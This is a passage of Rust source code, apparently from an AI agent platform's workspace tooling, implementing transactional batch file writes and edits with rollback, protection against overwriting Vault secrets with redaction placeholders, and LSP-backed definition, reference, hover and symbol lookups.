                    tool_err(
                        "invalid_arguments",
                        format!("files[{file_index}]: `content` must be a string"),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }
        };
        let overwrite = match item.get("overwrite") {
            None | Some(Value::Null) => false,
            Some(Value::Bool(b)) => *b,
            Some(_) => {
                return enrich_batch_file_error(
                    tool_err(
                        "invalid_arguments",
                        format!("files[{file_index}]: `overwrite` must be a boolean"),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }
        };
        let has_non_empty_content = content_opt.is_some_and(|s| !s.is_empty());
        let has_edit_fields = has_populated_edit_fields(item);

        if has_non_empty_content && has_edit_fields {
            return enrich_batch_file_error(
                tool_err(
                    "invalid_arguments",
                    format!(
                        "files[{file_index}]: provide either `content` (write mode) OR `old_text`/`new_text`/`edits` (edit mode), not both"
                    ),
                )
                .1,
                file_index,
                Some(rel.as_str()),
            );
        }
        if has_edit_fields && overwrite {
            return enrich_batch_file_error(
                tool_err(
                    "invalid_arguments",
                    format!(
                        "files[{file_index}]: `overwrite` is only valid with `content` (write mode)"
                    ),
                )
                .1,
                file_index,
                Some(rel.as_str()),
            );
        }
        let write_content = if has_edit_fields { None } else { content_opt };
        if !has_edit_fields && write_content.is_none() {
            return enrich_batch_file_error(
                tool_err(
                    "invalid_arguments",
                    format!(
                        "files[{file_index}]: provide either `content` (write mode) or `old_text`+`new_text` / `edits` (edit mode)"
                    ),
                )
                .1,
                file_index,
                Some(rel.as_str()),
            );
        }

        let expected_rev = item
            .get("expected_rev")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty());

        if let Some(content) = write_content {
            if content.len() > WORKSPACE_TEXT_MAX_BYTES {
                return enrich_batch_file_error(
                    tool_err(
                        "file_too_large",
                        format!("content exceeds the {WORKSPACE_TEXT_MAX_BYTES} byte limit"),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }
            if content.as_bytes().contains(&0) {
                return enrich_batch_file_error(
                    tool_err(
                        "binary_file_not_supported",
                        "content cannot contain NUL bytes",
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            if let Err(skill_err) = validate_workspace_skill_write(rel.as_str(), content) {
                return enrich_batch_file_error(
                    tool_err("invalid_skill_markdown", skill_err).1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            let existing = match read_workspace_file_bounded(
                config.identity(),
                agent_root.to_path_buf(),
                rel.clone(),
                WORKSPACE_TEXT_MAX_BYTES,
                false,
            )
            .await
            {
                Ok(ex) => Some(ex),
                Err(WorkspaceOpError::NotFound(_)) => None,
                Err(err) => {
                    return enrich_batch_file_error(
                        workspace_op_err_to_tool_result(err).1,
                        file_index,
                        Some(rel.as_str()),
                    );
                }
            };

            if let Some(ref ex) = existing {
                let current_rev = compute_file_rev(&ex.bytes);
                if !overwrite {
                    let line_count = std::str::from_utf8(&ex.bytes)
                        .ok()
                        .map(|s| split_logical_lines(&normalize_newlines(s)).len());
                    return enrich_batch_file_error(
                        json!({
                            "error": "already_exists",
                            "path": rel.as_str(),
                            "rev": current_rev,
                            "size": ex.total_size,
                            "total_lines": line_count,
                            "detail": "file already exists; use surgical `old_text`/`new_text` (or `edits`) or pass `overwrite: true` to replace the entire file",
                        }),
                        file_index,
                        Some(rel.as_str()),
                    );
                }
                if ex.total_size > WORKSPACE_TEXT_MAX_BYTES as u64 {
                    return enrich_batch_file_error(
                        tool_err(
                            "file_too_large",
                            format!(
                                "existing file exceeds the {WORKSPACE_TEXT_MAX_BYTES} byte transactional rollback snapshot limit"
                            ),
                        )
                        .1,
                        file_index,
                        Some(rel.as_str()),
                    );
                }
                if let Some(exp) = expected_rev
                    && exp != current_rev
                {
                    return enrich_batch_file_error(
                        json!({
                            "error": "conflict_rev_mismatch",
                            "path": rel.as_str(),
                            "expected_rev": exp,
                            "actual_rev": current_rev,
                            "detail": "file changed on disk since expected_rev; call `read_file` to inspect the latest content",
                        }),
                        file_index,
                        Some(rel.as_str()),
                    );
                }
            } else if let Some(exp) = expected_rev {
                return enrich_batch_file_error(
                    json!({
                        "error": "conflict_rev_mismatch",
                        "path": rel.as_str(),
                        "expected_rev": exp,
                        "actual_rev": Value::Null,
                        "detail": "expected_rev was provided, but the file does not exist yet",
                    }),
                    file_index,
                    Some(rel.as_str()),
                );
            }

            let existing_str = existing
                .as_ref()
                .and_then(|ex| std::str::from_utf8(&ex.bytes).ok());
            if let Some(marker) =
                find_introduced_redacted_placeholder(existing_str, content, &secret_names)
            {
                return enrich_batch_file_error(
                    tool_err(
                        "redacted_placeholder_forbidden",
                        format!(
                            "refusing to write literal placeholder '{marker}' to disk (would overwrite a real Vault secret)"
                        ),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            let encoded_bytes = if let Some(ref ex) = existing
                && let Ok(decoded_existing) = DecodedTextFile::decode(&ex.bytes)
            {
                decoded_existing.encode_overwrite(content)
            } else {
                content.as_bytes().to_vec()
            };
            if encoded_bytes.len() > WORKSPACE_TEXT_MAX_BYTES {
                return enrich_batch_file_error(
                    tool_err(
                        "file_too_large",
                        format!("encoded file exceeds the {WORKSPACE_TEXT_MAX_BYTES} byte limit"),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            total_staged_bytes = total_staged_bytes.saturating_add(encoded_bytes.len());
            if total_staged_bytes > EDIT_FILE_MAX_BATCH_BYTES {
                return enrich_batch_file_error(
                    tool_err(
                        "file_too_large",
                        format!(
                            "batch transaction exceeds the {EDIT_FILE_MAX_BATCH_BYTES} byte cumulative limit"
                        ),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            let updated_text = normalize_newlines(content);
            let total_lines = split_logical_lines(&updated_text).len();
            let bytes_written = encoded_bytes.len();
            let overwritten = existing.is_some();
            let original_bytes = existing.map(|ex| ex.bytes);

            staged.push(StagedBatchFile {
                rel,
                updated_text,
                encoded_bytes,
                overwrite_on_disk: overwrite,
                original_bytes,
                result_kind: BatchFileResultKind::Write {
                    bytes_written,
                    total_lines,
                    overwritten,
                },
            });
        } else {
            let operations = match parse_edit_operations(item) {
                Ok(ops) => ops,
                Err(msg) => {
                    return enrich_batch_file_error(
                        tool_err("invalid_arguments", msg).1,
                        file_index,
                        Some(rel.as_str()),
                    );
                }
            };

            let read_res = match read_workspace_file_bounded(
                config.identity(),
                agent_root.to_path_buf(),
                rel.clone(),
                WORKSPACE_TEXT_MAX_BYTES,
                true,
            )
            .await
            {
                Ok(r) => r,
                Err(err) => {
                    return enrich_batch_file_error(
                        workspace_op_err_to_tool_result(err).1,
                        file_index,
                        Some(rel.as_str()),
                    );
                }
            };

            let decoded = match DecodedTextFile::decode(&read_res.bytes) {
                Ok(d) => d,
                Err(err) => {
                    return enrich_batch_file_error(
                        text_decode_err_to_tool_result(err).1,
                        file_index,
                        Some(rel.as_str()),
                    );
                }
            };

            if let Some(exp) = expected_rev
                && exp != decoded.rev
            {
                return enrich_batch_file_error(
                    json!({
                        "error": "conflict_rev_mismatch",
                        "path": rel.as_str(),
                        "expected_rev": exp,
                        "actual_rev": decoded.rev,
                        "detail": "file changed on disk since expected_rev; call `read_file` to inspect the latest content",
                    }),
                    file_index,
                    Some(rel.as_str()),
                );
            }

            if !secret_names.is_empty() {
                for (op_idx, op) in operations.iter().enumerate() {
                    let edit_index = op_idx + 1;
                    let norm_old = normalize_newlines(&op.old_text);
                    if let Some(marker) = find_introduced_redacted_placeholder(
                        Some(&decoded.normalized_text),
                        &norm_old,
                        &secret_names,
                    ) {
                        return enrich_batch_file_error(
                            json!({
                                "error": "redacted_placeholder_forbidden",
                                "path": rel.as_str(),
                                "rev": decoded.rev,
                                "edit_index": edit_index,
                                "placeholder": marker,
                                "detail": format!(
                                    "edit #{edit_index} `old_text` contains Vault redaction marker '{marker}', which is scrubbed in `read_file` output and is not literally present on disk; narrow `old_text`/`new_text` to exclude redacted lines (or split edits above and below the secret line into `edits[]`)"
                                ),
                            }),
                            file_index,
                            Some(rel.as_str()),
                        );
                    }
                    let norm_new = normalize_newlines(&op.new_text);
                    if let Some(marker) = find_introduced_redacted_placeholder(
                        Some(&decoded.normalized_text),
                        &norm_new,
                        &secret_names,
                    ) {
                        return enrich_batch_file_error(
                            json!({
                                "error": "redacted_placeholder_forbidden",
                                "path": rel.as_str(),
                                "rev": decoded.rev,
                                "edit_index": edit_index,
                                "placeholder": marker,
                                "detail": format!(
                                    "edit #{edit_index} `new_text` contains Vault redaction marker '{marker}'; refusing to write literal placeholder to disk (exclude redacted lines from your edit or inject secrets via environment/Vault)"
                                ),
                            }),
                            file_index,
                            Some(rel.as_str()),
                        );
                    }
                }
            }

            let outcome = match apply_edits(&decoded.normalized_text, &operations) {
                Ok(out) => out,
                Err(err) => {
                    let (_, err_val) =
                        edit_apply_err_to_tool_result(rel.as_str(), &decoded.rev, err, redactor);
                    return enrich_batch_file_error(err_val, file_index, Some(rel.as_str()));
                }
            };

            if let Some(marker) = find_introduced_redacted_placeholder(
                Some(&decoded.normalized_text),
                &outcome.updated_text,
                &secret_names,
            ) {
                return enrich_batch_file_error(
                    tool_err(
                        "redacted_placeholder_forbidden",
                        format!(
                            "refusing to write literal placeholder '{marker}' to disk (would overwrite a real Vault secret)"
                        ),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            if let Err(skill_err) =
                validate_workspace_skill_write(rel.as_str(), &outcome.updated_text)
            {
                return enrich_batch_file_error(
                    tool_err("invalid_skill_markdown", skill_err).1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            let encoded_bytes = decoded.encode(&outcome.updated_text);
            if encoded_bytes.len() > WORKSPACE_TEXT_MAX_BYTES {
                return enrich_batch_file_error(
                    tool_err(
                        "file_too_large",
                        format!("edited file exceeds the {WORKSPACE_TEXT_MAX_BYTES} byte limit"),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            total_staged_bytes = total_staged_bytes.saturating_add(encoded_bytes.len());
            if total_staged_bytes > EDIT_FILE_MAX_BATCH_BYTES {
                return enrich_batch_file_error(
                    tool_err(
                        "file_too_large",
                        format!(
                            "batch transaction exceeds the {EDIT_FILE_MAX_BATCH_BYTES} byte cumulative limit"
                        ),
                    )
                    .1,
                    file_index,
                    Some(rel.as_str()),
                );
            }

            staged.push(StagedBatchFile {
                rel,
                updated_text: outcome.updated_text,
                encoded_bytes,
                overwrite_on_disk: true,
                original_bytes: Some(read_res.bytes),
                result_kind: BatchFileResultKind::Edit {
                    edits_applied: outcome.edits_applied,
                    match_tiers: outcome.match_tiers,
                },
            });
        }
    }

    // Phase 2: Sequential atomic commit under `<sandbox_uid>:<sandbox_uid>` with compensating OS rollback.
    for (commit_idx, item) in staged.iter().enumerate() {
        if let Err(err) = write_workspace_file_atomic(
            config.workspace_identity(),
            agent_root.to_path_buf(),
            item.rel.clone(),
            item.encoded_bytes.clone(),
            item.overwrite_on_disk,
        )
        .await
        {
            let mut rollback_all_ok = true;
            for prev in staged[..commit_idx].iter().rev() {
                let rb_res = match &prev.original_bytes {
                    Some(orig) => {
                        write_workspace_file_atomic(
                            config.workspace_identity(),
                            agent_root.to_path_buf(),
                            prev.rel.clone(),
                            orig.clone(),
                            true,
                        )
                        .await
                    }
                    None => {
                        unlink_workspace_created_file_atomic(
                            config.workspace_identity(),
                            agent_root.to_path_buf(),
                            prev.rel.clone(),
                        )
                        .await
                    }
                };
                if rb_res.is_err() {
                    rollback_all_ok = false;
                }
            }
            let (_, mut err_val) = enrich_batch_file_error(
                workspace_op_err_to_tool_result(err).1,
                commit_idx + 1,
                Some(item.rel.as_str()),
            );
            if let Some(map) = err_val.as_object_mut() {
                map.insert("rolled_back".to_string(), json!(rollback_all_ok));
            }
            return (false, err_val);
        }
    }

    // Phase 3: Two-phase grouped LSP sync & compact response generation (omitting `snippet`).
    let batch_lsp_inputs: Vec<(PathBuf, String)> = staged
        .iter()
        .map(|s| (s.rel.resolve_under(agent_root), s.updated_text.clone()))
        .collect();
    let batch_diags = if config.lsp_enabled() {
        config
            .lsp_manager()
            .collect_batch_post_edit_diagnostics(
                config,
                workdir.as_str(),
                agent_root,
                &batch_lsp_inputs,
            )
            .await
    } else {
        vec![Vec::new(); staged.len()]
    };

    let mut results = Vec::with_capacity(staged.len());
    let mut diagnostics_files = 0usize;

    for (item, raw_diags) in staged.into_iter().zip(batch_diags) {
        let new_rev = compute_file_rev(&item.encoded_bytes);
        mutations.push(CapturedWorkspaceMutation {
            path: item.rel.as_str().to_string(),
            existed_before: item.original_bytes.is_some(),
            before_oversized: item
                .original_bytes
                .as_ref()
                .is_some_and(|b| b.len() > WORKSPACE_JOURNAL_SNAPSHOT_MAX_BYTES),
            before_bytes: item.original_bytes,
            after_bytes: item.encoded_bytes,
            after_rev: new_rev.clone(),
        });
        let mut entry_json = match item.result_kind {
            BatchFileResultKind::Write {
                bytes_written,
                total_lines,
                overwritten,
            } => json!({
                "path": item.rel.as_str(),
                "mode": "write",
                "rev": new_rev,
                "bytes_written": bytes_written,
                "total_lines": total_lines,
                "overwritten": overwritten,
            }),
            BatchFileResultKind::Edit {
                edits_applied,
                match_tiers,
            } => json!({
                "path": item.rel.as_str(),
                "mode": "edit",
                "rev": new_rev,
                "edits_applied": edits_applied,
                "match_tiers": match_tiers,
            }),
        };

        if let Some((diag_json, truncated)) =
            format_post_edit_error_diagnostics(raw_diags, &item.updated_text)
            && let Some(map) = entry_json.as_object_mut()
        {
            diagnostics_files += 1;
            map.insert("diagnostics".to_string(), Value::Array(diag_json));
            map.insert("diagnostics_truncated".to_string(), json!(truncated));
        }

        results.push(entry_json);
    }

    let mut response = json!({
        "ok": true,
        "mutated": true,
        "files_mutated": results.len(),
        "results": results,
    });
    if diagnostics_files > 0
        && let Some(map) = response.as_object_mut()
    {
        map.insert("diagnostics_files".to_string(), json!(diagnostics_files));
    }
    (true, response)
}

const LSP_MAX_DEFINITIONS: usize = 20;
const LSP_MAX_REFERENCES: usize = 50;
const LSP_MAX_DOCUMENT_SYMBOLS: usize = 200;
const LSP_MAX_WORKSPACE_SYMBOLS: usize = 100;
const LSP_MAX_EXPLICIT_DIAGNOSTICS: usize = 50;
const LSP_DEFINITION_CONTEXT_LINES: usize = 5;

fn format_post_edit_error_diagnostics(
    raw_items: Vec<crate::lsp::LspDiagnosticItem>,
    text: &str,
) -> Option<(Vec<Value>, bool)> {
    let mut errors: Vec<(usize, usize, Option<String>, String)> = raw_items
        .into_iter()
        .filter(|item| item.severity == 1)
        .map(|item| {
            let (line_1, col_1) =
                crate::lsp::utf16_pos_to_1_based(Some(text), item.line_0, item.col_utf16);
            (line_1, col_1, item.code, item.message)
        })
        .collect();

    if errors.is_empty() {
        return None;
    }

    errors.sort_by(|a, b| (a.0, a.1, &a.2, &a.3).cmp(&(b.0, b.1, &b.2, &b.3)));
    let truncated = errors.len() > crate::lsp::POST_EDIT_MAX_DIAGNOSTICS;
    errors.truncate(crate::lsp::POST_EDIT_MAX_DIAGNOSTICS);

    let diag_json: Vec<Value> = errors
        .into_iter()
        .map(|(line, column, code, message)| {
            let mut obj = serde_json::Map::new();
            obj.insert("line".to_string(), json!(line));
            obj.insert("column".to_string(), json!(column));
            if let Some(c) = code {
                obj.insert("code".to_string(), json!(c));
            }
            obj.insert("message".to_string(), json!(message));
            Value::Object(obj)
        })
        .collect();

    Some((diag_json, truncated))
}

async fn attach_post_edit_lsp_diagnostics(
    response: &mut Value,
    config: &ShellExecConfig,
    agent_id: &str,
    agent_root: &Path,
    rel: &WorkspaceRelPath,
    text: &str,
) {
    if !config.lsp_enabled() {
        return;
    }
    let file_abs = rel.resolve_under(agent_root);
    let raw_items = config
        .lsp_manager()
        .collect_post_edit_diagnostics(config, agent_id, agent_root, &file_abs, text)
        .await;

    if let Some((diag_json, truncated)) = format_post_edit_error_diagnostics(raw_items, text)
        && let Some(map) = response.as_object_mut()
    {
        map.insert("diagnostics".to_string(), Value::Array(diag_json));
        map.insert("diagnostics_truncated".to_string(), json!(truncated));
    }
}

fn lsp_acquire_err_to_tool_result(err: crate::lsp::LspAcquireError) -> (bool, Value) {
    match err {
        crate::lsp::LspAcquireError::Disabled => tool_err(
            "lsp_disabled",
            "LSP bridge is disabled (KREWOS_LSP_ENABLED=0)",
        ),
        crate::lsp::LspAcquireError::UnsupportedLanguage => tool_err(
            "unsupported_language",
            "LSP supports Python (.py/.pyi), TypeScript/JS (.ts/.tsx/.js/.jsx/.mjs/.cjs), Rust (.rs), Go (.go), C/C++ (.c/.h/.cpp/.hpp/.cc/.cxx), and Bash (.sh/.bash)",
        ),
        crate::lsp::LspAcquireError::Installing { language, server } => (
            false,
            json!({
                "error": "lsp_installing",
                "language": language.as_str(),
                "server": server,
                "detail": format!(
                    "language server '{server}' is being auto-provisioned in the background; use `search_files`/`read_file` for now or retry shortly"
                ),
            }),
        ),
        crate::lsp::LspAcquireError::Unavailable { language, detail } => (
            false,
            json!({
                "error": "lsp_unavailable",
                "language": language.as_str(),
                "detail": detail,
            }),
        ),
        crate::lsp::LspAcquireError::Protocol(detail) => tool_err("lsp_error", detail),
    }
}

async fn read_lsp_source_file(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    raw_path: &str,
    secret_paths: &BTreeSet<String>,
) -> Result<(WorkspaceRelPath, PathBuf, String), (bool, Value)> {
    let rel =
        normalize_agent_workspace_path(raw_path, config.workspace_root(), workdir.as_str(), false)
            .map_err(workspace_op_err_to_tool_result)?;
    if secret_paths.contains(rel.as_str()) {
        return Err(tool_err(
            "secret_file_protected",
            "inspecting Vault materialized secret files via LSP is forbidden",
        ));
    }
    let read_res = read_workspace_file_bounded(
        config.identity(),
        agent_root.to_path_buf(),
        rel.clone(),
        WORKSPACE_TEXT_MAX_BYTES,
        true,
    )
    .await
    .map_err(workspace_op_err_to_tool_result)?;
    let decoded =
        DecodedTextFile::decode(&read_res.bytes).map_err(text_decode_err_to_tool_result)?;
    let file_abs = rel.resolve_under(agent_root);
    Ok((rel, file_abs, decoded.normalized_text))
}

enum LspTargetUriResolution {
    Workspace(WorkspaceRelPath),
    ProtectedSecret,
    External { file_name: String },
}

fn classify_lsp_target_uri(
    uri: &str,
    canon_agent_root: &Path,
    secret_paths: &BTreeSet<String>,
) -> LspTargetUriResolution {
    let Some(abs_path) = crate::lsp::uri_to_file_path(uri) else {
        return LspTargetUriResolution::External {
            file_name: "external".to_string(),
        };
    };
    let canon_target = fs::canonicalize(&abs_path).unwrap_or_else(|_| abs_path.clone());
    if let Ok(rel_os) = canon_target.strip_prefix(canon_agent_root) {
        let mut segs = Vec::new();
        for comp in rel_os.components() {
            match comp {
                std::path::Component::Normal(s) => {
                    if let Some(utf8) = s.to_str() {
                        segs.push(utf8);
                    } else {
                        return LspTargetUriResolution::ProtectedSecret;
                    }
                }
                _ => return LspTargetUriResolution::ProtectedSecret,
            }
        }
        let joined = segs.join("/");
        let Ok(rel) = WorkspaceRelPath::parse(&joined) else {
            return LspTargetUriResolution::ProtectedSecret;
        };
        if rel.as_str().is_empty() || secret_paths.contains(rel.as_str()) {
            return LspTargetUriResolution::ProtectedSecret;
        }
        return LspTargetUriResolution::Workspace(rel);
    }

    let file_name = abs_path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("external")
        .to_string();
    LspTargetUriResolution::External { file_name }
}

async fn load_cached_workspace_text(
    cache: &mut std::collections::HashMap<String, Option<String>>,
    config: &ShellExecConfig,
    agent_root: &Path,
    rel: &WorkspaceRelPath,
) -> Option<String> {
    if let Some(existing) = cache.get(rel.as_str()) {
        return existing.clone();
    }
    let loaded = read_workspace_file_bounded(
        config.identity(),
        agent_root.to_path_buf(),
        rel.clone(),
        WORKSPACE_TEXT_MAX_BYTES,
        true,
    )
    .await
    .ok()
    .and_then(|r| DecodedTextFile::decode(&r.bytes).ok())
    .map(|d| d.normalized_text);
    cache.insert(rel.as_str().to_string(), loaded.clone());
    loaded
}

fn find_first_workspace_lsp_language(agent_root: &Path) -> Option<crate::lsp::LspLanguage> {
    let mut stack = vec![(agent_root.to_path_buf(), 0usize)];
    let mut visited = 0usize;
    while let Some((dir, depth)) = stack.pop() {
        if depth > 4 || visited > 512 {
            break;
        }
        let Ok(entries) = fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            visited += 1;
            let Ok(ft) = entry.file_type() else {
                continue;
            };
            if ft.is_symlink() {
                continue;
            }
            let name = entry.file_name();
            let Some(name_str) = name.to_str() else {
                continue;
            };
            if ft.is_dir() {
                if !is_ignored_recursive_dir(name_str, true) {
                    stack.push((entry.path(), depth + 1));
                }
            } else if ft.is_file()
                && let Some((lang, _)) = crate::lsp::detect_lsp_language(&entry.path())
            {
                return Some(lang);
            }
        }
    }
    None
}

fn diagnostic_severity_label(sev: u8) -> &'static str {
    match sev {
        1 => "error",
        2 => "warning",
        3 => "info",
        _ => "hint",
    }
}

async fn exec_lsp(
    config: &ShellExecConfig,
    workdir: &AgentWorkdir,
    agent_root: &Path,
    arguments: &Value,
    secret_paths: &BTreeSet<String>,
) -> (bool, Value) {
    if !config.lsp_enabled() {
        return tool_err(
            "lsp_disabled",
            "LSP bridge is disabled (KREWOS_LSP_ENABLED=0)",
        );
    }

    let Some(action) = arguments
        .get("action")
        .and_then(Value::as_str)
        .map(str::trim)
    else {
        return tool_err("invalid_arguments", "missing required string 'action'");
    };

    let canon_agent_root =
        fs::canonicalize(agent_root).unwrap_or_else(|_| agent_root.to_path_buf());

    match action {
        "definition" | "references" | "hover" => {
            let Some(raw_path) = arguments.get("path").and_then(Value::as_str) else {
                return tool_err(
                    "invalid_arguments",
                    format!("missing required string 'path' for action '{action}'"),
                );
            };
            let line = match parse_optional_positive_usize(arguments, "line") {
                Ok(Some(v)) => v,
                Ok(None) => {
                    return tool_err(
                        "invalid_arguments",
                        format!("missing required 1-indexed integer 'line' for action '{action}'"),
                    );
                }
                Err(msg) => return tool_err("invalid_arguments", msg),
            };
            let column = match parse_optional_usize_zero_as_none(arguments, "column") {
                Ok(v) => v,
                Err(msg) => return tool_err("invalid_arguments", msg),
            };
            let symbol = arguments.get("symbol").and_then(Value::as_str);

            let (rel, file_abs, text) =
                match read_lsp_source_file(config, workdir, agent_root, raw_path, secret_paths)
                    .await
                {
                    Ok(t) => t,
                    Err(err) => return err,
                };

            let pos = match crate::lsp::resolve_lsp_position(&text, line, column, symbol) {
                Ok(p) => p,
                Err(err) => {
                    return (
                        false,
                        json!({
                            "error": err.code,
                            "path": rel.as_str(),
                            "detail": err.detail,
                            "line_preview": err.line_preview,
                        }),
                    );
                }
            };

            match action {
                "definition" => {
                    let locs = match config
                        .lsp_manager()
                        .goto_definition(
                            config,
                            workdir.as_str(),
                            agent_root,
                            &file_abs,
                            &text,
                            pos.line_0,
                            pos.col_utf16,
                        )
                        .await
                    {
                        Ok(l) => l,
                        Err(err) => return lsp_acquire_err_to_tool_result(err),
                    };

                    let mut text_cache = std::collections::HashMap::new();
                    text_cache.insert(rel.as_str().to_string(), Some(text));
                    let mut defs = Vec::new();
                    for loc in locs {
                        if defs.len() >= LSP_MAX_DEFINITIONS {
                            break;
                        }
                        match classify_lsp_target_uri(&loc.uri, &canon_agent_root, secret_paths) {
                            LspTargetUriResolution::ProtectedSecret => continue,
                            LspTargetUriResolution::External { file_name } => {
                                defs.push(json!({
                                    "external": true,
                                    "file": file_name,
                                    "line": (loc.line_0 as usize).saturating_add(1),
                                    "column": (loc.col_utf16 as usize).saturating_add(1),
                                    "detail": "definition resides in an external library/toolchain outside the workspace; use action=\"hover\" to inspect its type signature and docs",
                                }));
                            }
                            LspTargetUriResolution::Workspace(target_rel) => {
                                let Some(target_text) = load_cached_workspace_text(
                                    &mut text_cache,
                                    config,
                                    agent_root,
                                    &target_rel,
                                )
                                .await
                                else {
                                    continue;
                                };
                                let (def_line, def_col) = crate::lsp::utf16_pos_to_1_based(
                                    Some(&target_text),
                                    loc.line_0,
                                    loc.col_utf16,
                                );
                                let start_l =
                                    def_line.saturating_sub(LSP_DEFINITION_CONTEXT_LINES).max(1);
                                let total_l = split_logical_lines(&target_text).len().max(1);
                                let end_l = (def_line + LSP_DEFINITION_CONTEXT_LINES).min(total_l);
                                let preview =
                                    read_numbered_slice(&target_text, Some(start_l), Some(end_l))
                                        .map(|s| s.content)
                                        .unwrap_or_default();
                                defs.push(json!({
                                    "path": target_rel.as_str(),
                                    "line": def_line,
                                    "column": def_col,
                                    "preview": preview,
                                }));
                            }
                        }
                    }

                    (
                        true,
                        json!({
                            "ok": true,
                            "action": "definition",
                            "path": rel.as_str(),
                            "resolved_line": pos.line_1,
                            "resolved_column": pos.col_1,
                            "definitions": defs,
                        }),
                    )
                }
                "references" => {
                    let locs = match config
                        .lsp_manager()
                        .find_references(
                            config,
                            workdir.as_str(),
                            agent_root,
                            &file_abs,
                            &text,
                            pos.line_0,
                            pos.col_utf16,
                        )
                        .await
                    {
                        Ok(l) => l,
                        Err(err) => return lsp_acquire_err_to_tool_result(err),
                    };

                    let mut text_cache = std::collections::HashMap::new();
                    text_cache.insert(rel.as_str().to_string(), Some(text));
                    let mut refs = Vec::new();
                    let mut truncated = false;
                    for loc in locs {
                        let LspTargetUriResolution::Workspace(target_rel) =
                            classify_lsp_target_uri(&loc.uri, &canon_agent_root, secret_paths)
                        else {
                            continue;
                        };
                        let Some(target_text) = load_cached_workspace_text(
                            &mut text_cache,
                            config,
                            agent_root,
                            &target_rel,
                        )
                        .await
                        else {
                            continue;
                        };
                        if refs.len() >= LSP_MAX_REFERENCES {
                            truncated = true;
                            break;
                        }
                        let (ref_line, ref_col) = crate::lsp::utf16_pos_to_1_based(
                            Some(&target_text),
                            loc.line_0,
                            loc.col_utf16,
                        );
                        let lines = split_logical_lines(&target_text);
                        let line_preview = lines
                            .get(ref_line.saturating_sub(1))
                            .map(|s| truncate_line_preview(s.trim(), SEARCH_MATCH_LINE_MAX_BYTES))
                            .unwrap_or_default();
                        refs.push(json!({
                            "path": target_rel.as_str(),
                            "line": ref_line,
                            "column": ref_col,
                            "preview": line_preview,
                        }));
                    }

                    (
                        true,
                        json!({
                            "ok": true,
                            "action": "references",
                            "path": rel.as_str(),
                            "resolved_line": pos.line_1,
                            "resolved_column": pos.col_1,
                            "references": refs,
                            "truncated": truncated,
                        }),
                    )
                }
                _ => {
                    let hover_md = match config
                        .lsp_manager()
                        .hover(
                            config,
                            workdir.as_str(),
                            agent_root,
                            &file_abs,
                            &text,
                            pos.line_0,
                            pos.col_utf16,
                        )
                        .await
                    {
                        Ok(h) => h,
                        Err(err) => return lsp_acquire_err_to_tool_result(err),
                    };

                    (
                        true,
                        json!({
                            "ok": true,
                            "action": "hover",
                            "path": rel.as_str(),
                            "resolved_line": pos.line_1,
                            "resolved_column": pos.col_1,
                            "hover": hover_md,
                        }),
                    )
                }
            }
        }
        "symbols" => {
            let query = arguments
                .get("query")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty());
            let raw_path = arguments
                .get("path")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty());

            if let Some(q) = query {
                let (anchor_opt, lang) = if let Some(rp) = raw_path {
                    let (_, file_abs, text) =
                        match read_lsp_source_file(config, workdir, agent_root, rp, secret_paths)
                            .await
                        {
                            Ok(t) => t,
                            Err(err) => return err,
                        };
                    let Some((detected_lang, _)) = crate::lsp::detect_lsp_language(&file_abs)
                    else {
                        return lsp_acquire_err_to_tool_result(
                            crate::lsp::LspAcquireError::UnsupportedLanguage,
                        );
                    };
                    (Some((file_abs, text)), detected_lang)
                } else {
                    let Some(detected_lang) = find_first_workspace_lsp_language(agent_root) else {
                        return tool_err(
                            "unsupported_language",
                            "could not infer workspace language for `symbols` query; pass a representative source `path`",
                        );
                    };
                    (None, detected_lang)
                };

                let anchor_ref = anchor_opt.as_ref().map(|(p, t)| (p.as_path(), t.as_str()));
                let raw_syms = match config
                    .lsp_manager()
                    .workspace_symbols(config, workdir.as_str(), agent_root, (anchor_ref, lang), q)
                    .await
                {
                    Ok(s) => s,
                    Err(err) => return lsp_acquire_err_to_tool_result(err),
                };

                let mut syms = Vec::new();
                let mut truncated = false;
                for sym in raw_syms {
                    let LspTargetUriResolution::Workspace(target_rel) =
                        classify_lsp_target_uri(&sym.uri, &canon_agent_root, secret_paths)
                    else {
                        continue;
                    };
                    if syms.len() >= LSP_MAX_WORKSPACE_SYMBOLS {
                        truncated = true;
                        break;
                    }
                    syms.push(json!({
                        "name": sym.name,
                        "kind": sym.kind,
                        "path": target_rel.as_str(),
                        "line": (sym.line_0 as usize).saturating_add(1),
                        "column": (sym.col_utf16 as usize).saturating_add(1),
                        "container": sym.container,
                    }));
                }

                (
                    true,
                    json!({
                        "ok": true,
                        "action": "symbols",
                        "query": q,
                        "symbols": syms,
                        "truncated": truncated,
                    }),
                )
            } else {
                let Some(rp) = raw_path else {
                    return tool_err(
                        "invalid_arguments",
                        "provide `path` for file outline symbols or `query` for workspace symbol search",
                    );
                };
                let (rel, file_abs, text) =
                    match read_lsp_source_file(config, workdir, agent_root, rp, secret_paths).await
                    {
                        Ok(t) => t,
                        Err(err) => return err,
                    };
                let raw_syms = match config
                    .lsp_manager()
                    .document_symbols(config, workdir.as_str(), agent_root, &file_abs, &text)
                    .await
                {
                    Ok(s) => s,
                    Err(err) => return lsp_acquire_err_to_tool_result(err),
                };
                let truncated = raw_syms.len() > LSP_MAX_DOCUMENT_SYMBOLS;
                let syms: Vec<Value> = raw_syms
                    .into_iter()
                    .take(LSP_MAX_DOCUMENT_SYMBOLS)
                    .map(|sym| {
                        let (line, column) = crate::lsp::utf16_pos_to_1_based(
                            Some(&text),
                            sym.line_0,
